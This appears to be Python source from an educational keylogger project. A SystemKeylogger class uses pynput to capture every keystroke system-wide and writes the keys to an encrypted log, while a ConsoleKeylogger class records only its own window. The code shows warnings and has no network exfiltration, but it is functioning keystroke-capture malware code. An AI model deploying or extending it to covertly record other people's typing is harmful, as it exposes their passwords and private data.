"""
Educational Keylogger - OS Input Hooks Implementation
Learning: Keyboard event capture, OS hooks, buffer management
"""

import threading
import time
from datetime import datetime
from abc import ABC, abstractmethod
from .log_manager import LogManager
import logging

logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

# Import pynput for system-wide keyboard hooks
from pynput import keyboard


class KeyloggerBase(ABC):
    """Base class for keylogger implementations"""
    
    def __init__(self, log_dir="./logs", password="educational_purpose_only"):
        self.log_manager = LogManager(log_dir, password)
        self.is_running = False
        self.events_buffer = []
        self.buffer_lock = threading.Lock()
        self.buffer_size = 5  # Flush every 5 events
        
        # Statistics tracking
        self.stats = {
            'keys_captured': 0,
            'start_time': None,
            'special_keys': 0
        }
        
        logger.info("Keylogger initialized")
    
    def process_event(self, key_event):
        """Process a single key event with buffering"""
        with self.buffer_lock:
            self.events_buffer.append(key_event)
            self.stats['keys_captured'] += 1
            
            # Count special keys
            special_keys = ['Key.enter', 'Key.space', 'Key.tab', 'Key.backspace', 'Key.esc']
            if key_event.get('key') in special_keys:
                self.stats['special_keys'] += 1
            
            # Auto-flush when buffer is full
            if len(self.events_buffer) >= self.buffer_size:
                self._flush_buffer()
    
    def _flush_buffer(self):
        """Write buffered events to encrypted log"""
        if not self.events_buffer:
            return
        
        self.log_manager.write_events(self.events_buffer)
        count = len(self.events_buffer)
        self.events_buffer = []
        logger.debug(f"Flushed {count} events to log")
    
    @abstractmethod
    def start_capture(self):
        """Start capturing keystrokes"""
        pass
    
    def stop_capture(self):
        """Stop capturing and flush remaining events"""
        self.is_running = False
        self._flush_buffer()
        logger.info("Keylogger stopped")
        
        # Show statistics
        if self.stats['start_time']:
            runtime = (datetime.now() - self.stats['start_time']).seconds
            logger.info(f"Runtime: {runtime}s | Keys captured: {self.stats['keys_captured']} | Special keys: {self.stats['special_keys']}")


class SystemKeylogger(KeyloggerBase):
    """
    System-wide keylogger using pynput
    Captures ALL keyboard input across the system
    """
    
    def __init__(self, log_dir="./logs", password="educational_purpose_only"):
        super().__init__(log_dir, password)
        self.listener = None
    
    def on_press(self, key):
        """Callback when a key is pressed"""
        try:
            # Get key representation
            if hasattr(key, 'char') and key.char:
                key_str = key.char
            else:
                key_str = str(key)
            
            # Create event
            event = {
                'timestamp': datetime.now().isoformat(),
                'key': key_str,
                'event_type': 'press'
            }
            
            self.process_event(event)
            
        except Exception as e:
            logger.error(f"Error in on_press: {e}")
    
    def on_release(self, key):
        """Callback when a key is released - stops on ESC"""
        if key == keyboard.Key.esc:
            logger.info("ESC pressed - stopping...")
            self.stop_capture()
            return False  # Stop listener
    
    def start_capture(self):
        """Start system-wide key capture"""
        self.is_running = True
        self.stats['start_time'] = datetime.now()
        
        logger.warning("=" * 50)
        logger.warning("EDUCATIONAL SYSTEM KEYLOGGER ACTIVE")
        logger.warning("Capturing ALL keyboard input on this system")
        logger.warning("Press ESC to stop")
        logger.warning("=" * 50)
        
        # Create and start listener
        self.listener = keyboard.Listener(
            on_press=self.on_press,
            on_release=self.on_release
        )
        self.listener.start()
        
        # Wait for listener to finish (blocks until ESC pressed)
        self.listener.join()
        
        logger.info("Keylogger session ended")


class ConsoleKeylogger(KeyloggerBase):
    """
    Console-based keylogger for learning
    Captures input typed into this console window only
    """
    
    def start_capture(self):
        """Capture input from console"""
        self.is_running = True
        self.stats['start_time'] = datetime.now()
        
        logger.info("=" * 50)
        logger.info("EDUCATIONAL CONSOLE KEYLOGGER ACTIVE")
        logger.info("Only captures what you type in THIS window")
        logger.info("Type 'quit' to stop, 'stats' for statistics")
        logger.info("=" * 50)
        
        try:
            while self.is_running:
                # Get user input line
                user_input = input("> ")
                
                # Check for commands
                if user_input.lower() == 'quit':
                    self.stop_capture()
                    break
                elif user_input.lower() == 'stats':
                    self._show_stats()
                    continue
                
                # Log each character typed
                for char in user_input:
                    event = {
                        'timestamp': datetime.now().isoformat(),
                        'key': char,
                        'event_type': 'press'
                    }
                    self.process_event(event)
                
                # Log the Enter key
                event = {
                    'timestamp': datetime.now().isoformat(),
                    'key': 'Key.enter',
                    'event_type': 'press'
                }
                self.process_event(event)
                
        except KeyboardInterrupt:
            self.stop_capture()
    
    def _show_stats(self):
        """Display current statistics"""
        if self.stats['start_time']:
            runtime = (datetime.now() - self.stats['start_time']).seconds
            print(f"\n--- Statistics ---")
            print(f"Runtime: {runtime}s")
            print(f"Keys captured: {self.stats['keys_captured']}")
            print(f"Special keys: {self.stats['special_keys']}")
            print(f"Log file: {self.log_manager.current_log_file.name}\n")